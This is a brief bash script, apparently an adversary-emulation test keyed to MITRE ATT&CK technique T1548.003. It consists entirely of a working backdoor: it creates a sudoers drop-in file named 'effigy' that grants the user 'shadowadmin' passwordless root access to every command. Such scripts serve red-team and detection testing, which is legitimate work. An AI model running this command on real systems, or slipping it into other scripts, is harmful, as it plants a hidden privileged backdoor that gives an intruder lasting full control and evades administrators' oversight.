#!/usr/bin/env bash
# T1548.003 - Abuse Elevation Control: Sudo and Sudo Caching (persist rule)
set -e
mkdir -p /etc/sudoers.d
echo 'shadowadmin ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/effigy
